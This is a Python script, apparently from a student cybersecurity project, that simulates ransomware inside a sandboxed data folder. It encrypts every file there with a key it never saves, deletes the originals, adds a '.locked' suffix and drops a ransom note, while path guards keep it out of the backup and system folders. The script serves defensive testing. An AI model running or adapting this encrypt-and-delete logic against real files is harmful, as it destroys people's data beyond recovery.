"""simulator/simulasi_ransom.py — Red Team Simulator (terkunci ke DATA_DIR).

Simulator ini HANYA boleh bekerja di dalam zona DATA_DIR (shared/config.py).
Ia secara keras menolak menyentuh BACKUP_DIR (vault backup terpisah),
STATE_DIR, SECRET_DIR, maupun APP_DIR (kode sistem).

Jalankan:  python simulator/simulasi_ransom.py [--delay 0.15]
"""
from __future__ import annotations

import argparse
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from cryptography.fernet import Fernet

from shared import config

TARGET_DIR = config.DATA_DIR.resolve()
FORBIDDEN_DIRS = (
    config.BACKUP_DIR.resolve(),
    config.STATE_DIR.resolve(),
    config.SECRET_DIR.resolve(),
    config.APP_DIR.resolve(),
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s [SIMULATOR] %(message)s", datefmt="%H:%M:%S")
log = logging.getLogger("simulasi_ransom")

RANSOM_NOTE_TEXT = """!!! BERKAS ANDA TELAH DIENKRIPSI (SIMULASI UAS) !!!

Ini adalah SIMULASI ransomware untuk proyek UAS Praktikum Cyber Security
Kelompok 1 (RansomGuard). Berkas yang dienkripsi hanya berada di zona
DATA_DIR terisolasi. Vault backup, kunci HMAC, dan kode sistem berada di
zona terpisah sehingga tidak dapat dijangkau simulator ini.
"""


def guard_path(path: Path) -> Path:
    """Path guard ketat: tolak semua path di luar DATA_DIR atau di zona terlarang."""
    resolved = path.resolve()
    for fdir in FORBIDDEN_DIRS:
        if resolved == fdir or fdir in resolved.parents:
            raise SystemExit(f"DITOLAK KERAS: {resolved} berada di zona terlindungi ({fdir}).")
    if TARGET_DIR not in resolved.parents and resolved != TARGET_DIR:
        raise SystemExit(f"DITOLAK: {resolved} berada di luar DATA_DIR ({TARGET_DIR}).")
    return resolved


def collect_victims() -> list[Path]:
    victims: list[Path] = []
    for path in sorted(TARGET_DIR.rglob("*")):
        if not path.is_file():
            continue
        if path.suffix == ".locked" or path.name == config.RANSOM_NOTE:
            continue
        victims.append(guard_path(path))
    return victims


def encrypt_file(path: Path, fernet: Fernet) -> Path:
    guard_path(path)
    data = path.read_bytes()
    locked = path.with_name(path.name + ".locked")
    locked.write_bytes(fernet.encrypt(data))
    path.unlink()
    return locked


def main() -> None:
    parser = argparse.ArgumentParser(description="Simulator ransomware AMAN (terisolasi ke DATA_DIR).")
    parser.add_argument("--delay", type=float, default=0.15, help="Jeda antar-berkas (detik).")
    args = parser.parse_args()

    if not TARGET_DIR.exists():
        raise SystemExit(f"DATA_DIR belum ada ({TARGET_DIR}). Jalankan dulu: python setup_target.py")

    victims = collect_victims()
    if not victims:
        raise SystemExit("Tidak ada berkas di DATA_DIR. Jalankan dulu: python setup_target.py")

    fernet = Fernet(Fernet.generate_key())
    log.info("Simulasi serangan dimulai di %s (%d sasaran).", TARGET_DIR, len(victims))

    encrypted = 0
    for victim in victims:
        locked = encrypt_file(victim, fernet)
        encrypted += 1
        log.info("Terenkripsi (%d/%d): %s -> %s", encrypted, len(victims), victim.name, locked.name)
        time.sleep(args.delay)

    note = guard_path(TARGET_DIR / config.RANSOM_NOTE)
    note.write_text(RANSOM_NOTE_TEXT, encoding="utf-8")
    log.info("Catatan tebusan ditinggalkan. Simulasi selesai: %d berkas terenkripsi.", encrypted)


if __name__ == "__main__":
    main()
